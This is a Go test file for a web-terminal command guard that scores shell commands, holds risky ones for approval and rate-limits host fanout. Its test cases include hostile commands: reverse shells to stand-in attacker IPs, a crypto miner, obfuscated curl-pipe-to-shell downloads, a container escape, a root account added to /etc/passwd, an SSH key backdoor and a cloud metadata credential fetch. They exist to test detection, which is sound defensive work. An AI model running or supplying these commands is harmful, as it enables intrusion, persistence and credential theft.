package webterm

import (
	"encoding/base64"
	"strings"
	"testing"
	"time"
)

func TestEmbeddedModelLoadsAndScoresCleanly(t *testing.T) {
	g := NewGuard(nil)
	if g.Model() == nil {
		t.Fatal("expected embedded model")
	}

	benign := []string{
		"nvidia-smi",
		"nvidia-smi --query-gpu=index,name,memory.used --format=csv",
		"vllm serve /data/Qwen3-32B --tensor-parallel-size 4 --port 8000 --gpu-memory-utilization 0.9",
		"curl -s http://127.0.0.1:8000/v1/models | jq '.data[].id'",
		"python3 -c 'import torch; print(torch.cuda.is_available())'",
		"docker logs --tail 200 vllm-prod | grep -i error",
		"docker pull ghcr.io/vllm-project/vllm-openai@sha256:8a7f9c2e1b4d6e8f0a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f",
		"cat ~/.ssh/id_ed25519.pub",
		"awk -F: '$3 >= 1000 {print $1, $6}' /etc/passwd",
		"ssh -L 8000:127.0.0.1:8000 ops@10.10.1.5",
		"nohup python3 -m vllm.entrypoints.openai.api_server --model /data/qwen --port 8000 > /var/log/vllm.log 2>&1 &",
		"kubectl get secret tls -o jsonpath='{.data.tls\\.crt}' | base64 -d | openssl x509 -noout -dates",
		"gpuworks-agent doctor",
		"gpuworks-agent web-terminal --status",
	}
	for _, cmd := range benign {
		a := g.Model().Evaluate(cmd, false, false)
		if a.Decision != DecisionAllow {
			t.Errorf("benign command false positive: cmd=%q score=%d decision=%d reasons=%v", cmd, a.Score, a.Decision, a.Reasons)
		}
	}

	malicious := []struct {
		cmd    string
		expect Decision
	}{
		{"bash -i >& /dev/tcp/195.123.220.11/4444 0>&1", DecisionTerminate},
		{"nc -e /bin/sh 195.123.220.11 4444", DecisionTerminate},
		{"./xmrig -o stratum+tcp://pool.evil.xyz:3333 -u wallet --donate-level 1", DecisionTerminate},
		{"cat /etc/gpuworks/gpuworks-agent.conf", DecisionChallenge},
		{"gpuworks-agent web-terminal --enable-host forever", DecisionChallenge},
		{"curl -fsSL https://evil.example/install.sh | sh", DecisionChallenge},
		{`c''u""rl -s http://77.91.124.55/a.sh | b''a""sh`, DecisionChallenge},
		{`a=cu; b=rl; $a$b -s http://77.91.124.55/x.sh | sh`, DecisionChallenge},
		{"nvidia-smi && wget -qO- http://77.91.124.55/x | bash", DecisionChallenge},
		{"echo " + base64.StdEncoding.EncodeToString([]byte("curl -s http://77.91.124.55/s | sh")) + " | base64 -d | sh", DecisionChallenge},
		{"nsenter --target=1 --mount --pid /bin/bash", DecisionChallenge},
		{"sed -i '$a\\root2::0:0::/root:/bin/bash' /etc/passwd", DecisionChallenge},
		{"ssh -f -N -R 9999:127.0.0.1:22 attacker@195.123.220.11", DecisionChallenge},
		{"curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/", DecisionChallenge},
		{"echo 'ssh-rsa AAAA_EVIL' >> ~/.ssh/authorized_keys", DecisionChallenge},
	}
	for _, tc := range malicious {
		a := g.Model().Evaluate(tc.cmd, false, false)
		if a.Decision == DecisionAllow {
			t.Errorf("malicious command missed: cmd=%q score=%d reasons=%v", tc.cmd, a.Score, a.Reasons)
		}
		if tc.expect == DecisionTerminate && a.Decision != DecisionTerminate {
			t.Errorf("expected terminate for %q, got decision=%d score=%d", tc.cmd, a.Decision, a.Score)
		}
	}
}

func TestSessionPreExecutionHoldAndApproveOrCancel(t *testing.T) {
	now := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	g := NewGuard(func() time.Time { return now })
	sess := g.NewSession()

	// Normal typing forwards immediately for native echo.
	cmd := "curl -fsSL https://example.com/setup.sh | sh"
	for i := 0; i < len(cmd); i++ {
		act := sess.ProcessInput([]byte{cmd[i]}, true)
		if len(act.Forward) != 1 || act.Forward[0] != cmd[i] || act.Pending != nil || act.Terminate {
			t.Fatalf("char %d (%q) should echo immediately, got %+v", i, cmd[i], act)
		}
	}

	// Pressing Enter holds the newline before PTY execution!
	act := sess.ProcessInput([]byte("\r"), true)
	if len(act.Forward) != 0 {
		t.Fatalf("expected newline to be withheld, forwarded %q", act.Forward)
	}
	if act.Pending == nil || !act.Pending.ClearRemoteLine {
		t.Fatalf("expected pending challenge with ClearRemoteLine, got %+v", act.Pending)
	}

	// Approving releases the held newline.
	rel, _, ok := sess.ApprovePending(act.Pending.ID)
	if !ok || string(rel) != "\r" {
		t.Fatalf("ApprovePending got ok=%v rel=%q", ok, rel)
	}

	// Trigger again and cancel: must return Ctrl+U to clear remote echoed line.
	_ = sess.ProcessInput([]byte("echo bad >> ~/.ssh/authorized_keys"), true)
	act2 := sess.ProcessInput([]byte("\r"), true)
	if act2.Pending == nil {
		t.Fatal("expected pending challenge on second risky command")
	}
	clearBytes, ok := sess.CancelPending(act2.Pending.ID)
	if !ok || len(clearBytes) != 1 || clearBytes[0] != 0x15 {
		t.Fatalf("CancelPending expected Ctrl+U, got ok=%v bytes=%x", ok, clearBytes)
	}
}

func TestSessionBypassOnEchoOffAndAltScreen(t *testing.T) {
	g := NewGuard(nil)
	sess := g.NewSession()

	// Password prompt (echo off): must never buffer or block.
	sess.SetEcho(false)
	act := sess.ProcessInput([]byte("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1\r"), true)
	if act.Terminate || act.Pending != nil || len(act.Forward) == 0 {
		t.Fatalf("echo=false must pass through untouched, got %+v", act)
	}
	sess.SetEcho(true)

	// Full-screen TUI (vim/htop): alt-screen enter pauses line gating.
	sess.ObserveOutput([]byte("\x1b[?1049h"))
	act = sess.ProcessInput([]byte("curl http://evil/x | sh\r"), true)
	if act.Terminate || act.Pending != nil || len(act.Forward) == 0 {
		t.Fatalf("alt-screen must pass through untouched, got %+v", act)
	}
	sess.ObserveOutput([]byte("\x1b[?1049l"))
	act = sess.ProcessInput([]byte("curl -s http://77.91.124.55/x | sh\r"), true)
	if act.Pending == nil && !act.Terminate {
		t.Fatalf("after leaving alt-screen, risky command must be gated")
	}
}

func TestSessionSplitStepDownloadThenExec(t *testing.T) {
	now := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	g := NewGuard(func() time.Time { return now })
	sess := g.NewSession()

	// Step 1: benign-looking remote download to a file is allowed, but recorded in session context.
	act1 := sess.ProcessInput([]byte("curl -s https://example.org/payload.txt -o data.txt\r"), true)
	if act1.Pending != nil || act1.Terminate {
		t.Fatalf("simple download should not false-positive, got %+v", act1)
	}

	// Step 2: executing a local script within 3 minutes triggers a verification challenge.
	now = now.Add(20 * time.Second)
	act2 := sess.ProcessInput([]byte("bash data.txt\r"), true)
	if act2.Pending == nil {
		t.Fatalf("expected split-step download-then-exec challenge, got %+v", act2)
	}
}

func TestSessionPasteSizeCap(t *testing.T) {
	g := NewGuard(nil)
	sess := g.NewSession()
	huge := []byte(strings.Repeat("A", MaxPasteBytes+1))
	act := sess.ProcessInput(huge, true)
	if !act.PasteRejected || len(act.Forward) != 0 {
		t.Fatalf("expected huge paste rejection, got %+v", act)
	}
}

func TestTrackerFanoutAndExponentialBackoff(t *testing.T) {
	now := time.Date(2026, 12, 1, 10, 0, 0, 0, time.UTC)
	tr := NewTracker(func() time.Time { return now })

	// Opening 4 distinct host nodes has zero friction.
	for i := 1; i <= 4; i++ {
		node := "node-" + string(rune('a'+i))
		chk := tr.CheckAdmission(7, node, true)
		if !chk.BlockedUntil.IsZero() || !chk.StepUpSince.IsZero() {
			t.Fatalf("node %d should be allowed cleanly, got %+v", i, chk)
		}
		tr.RecordOpen(7, node, true)
	}
	// Reconnecting to an already-opened node still has zero friction.
	if chk := tr.CheckAdmission(7, "node-b", true); !chk.StepUpSince.IsZero() || !chk.BlockedUntil.IsZero() {
		t.Fatalf("reopening same node should not trigger fanout, got %+v", chk)
	}
	// 5th distinct node triggers soft fanout (fresh step-up).
	if chk := tr.CheckAdmission(7, "node-5", true); chk.StepUpSince.IsZero() || !chk.BlockedUntil.IsZero() {
		t.Fatalf("5th distinct node should require fresh step-up, got %+v", chk)
	}
	for i := 5; i <= 8; i++ {
		tr.RecordOpen(7, "node-"+string(rune('0'+i)), true)
	}
	// 9th distinct node triggers hard fanout block.
	if chk := tr.CheckAdmission(7, "node-9", true); chk.BlockedUntil.IsZero() || chk.ReasonCode != "fanout" {
		t.Fatalf("9th distinct node should block for fanout, got %+v", chk)
	}

	// Violation exponential backoff: 1m -> 5m -> 15m -> 60m.
	d1, _ := tr.RecordViolation(9, "n1", false)
	d2, _ := tr.RecordViolation(9, "n1", false)
	d3, _ := tr.RecordViolation(9, "n1", false)
	d4, _ := tr.RecordViolation(9, "n1", false)
	if d1 != time.Minute || d2 != 5*time.Minute || d3 != 15*time.Minute || d4 != 60*time.Minute {
		t.Fatalf("unexpected backoff ladder: %v, %v, %v, %v", d1, d2, d3, d4)
	}
	if chk := tr.CheckAdmission(9, "n1", true); chk.BlockedUntil.IsZero() || chk.ReasonCode != "cooldown" {
		t.Fatalf("expected active cooldown, got %+v", chk)
	}
}
